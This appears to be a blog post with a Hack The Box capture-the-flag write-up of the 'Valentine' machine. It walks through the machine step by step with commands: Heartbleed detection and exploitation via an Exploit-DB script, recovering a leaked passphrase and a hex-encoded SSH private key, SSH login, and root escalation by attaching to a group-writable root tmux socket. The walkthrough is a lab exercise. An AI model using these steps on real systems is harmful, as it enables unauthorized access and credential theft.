---
layout: post
title:  "Valentine"
date:   2026-12-02 18:10:20 -0500
categories: HTB-machine linux easy
tags: HTB CTF writeup heartbleed openssl ssh tmux hex-decode
---

{% raw %}
## Recon

I started with an nmap scan. Three ports are open.

| Port | Service | Details |
|------|---------|---------|
| 22 | SSH | OpenSSH 5.9p1 |
| 80 | HTTP | Apache 2.2.22 |
| 443 | HTTPS | Apache 2.2.22 |

Port 443 is the interesting one. An old Apache with HTTPS can be vulnerable to Heartbleed (CVE-2014-0160), so I checked it with the nmap script.

```bash
nmap --script ssl-heartbleed -p 443 TARGET
```

The script says the server is vulnerable.

## Foothold

### Heartbleed

Heartbleed lets us read random chunks of the server's memory through the TLS heartbeat. I used the exploit from exploitdb to dump some memory.

```bash
python2 /usr/share/exploitdb/exploits/multiple/remote/32764.py TARGET
```

In the leaked memory there is a base64 string. I decoded it.

```bash
echo aGVhcnRibGVlZGJlbGlldmV0aGVoeXBl | base64 -d
```

```text
heartbleedbelievethehype
```

This looks like a passphrase for something. I kept it for later.

### The SSH key

The web server has a `/dev/hype_key` file. The content is an RSA private key, but it is written as hex text. I used `xxd -r -p` to turn the hex back into the real key file.

```bash
curl http://TARGET/dev/hype_key | xxd -r -p > hype.key
```

The key is encrypted, so I removed the passphrase with openssl. The passphrase is the one from Heartbleed.

```bash
openssl rsa -in hype.key -out hype_dec.key
```

Then I logged in over SSH as `hype`.

```bash
chmod 600 hype_dec.key
ssh -i hype_dec.key hype@TARGET
```

## User

Once I was in as `hype`, I could read `user.txt`.

```bash
cat user.txt
```

## Root

While looking around the file system, I found `/.devs/dev_sess`. It is a tmux socket owned by `root:hype` with the permissions `srw-rw----`. So our group can use it.

There is also a root tmux session running (PID 1041). Because we can read and write the socket, we can attach to that root session with the `-S` option.

```bash
tmux -S /.devs/dev_sess
```

This drops us straight into a root shell, and from there I read `root.txt`.
{% endraw %}
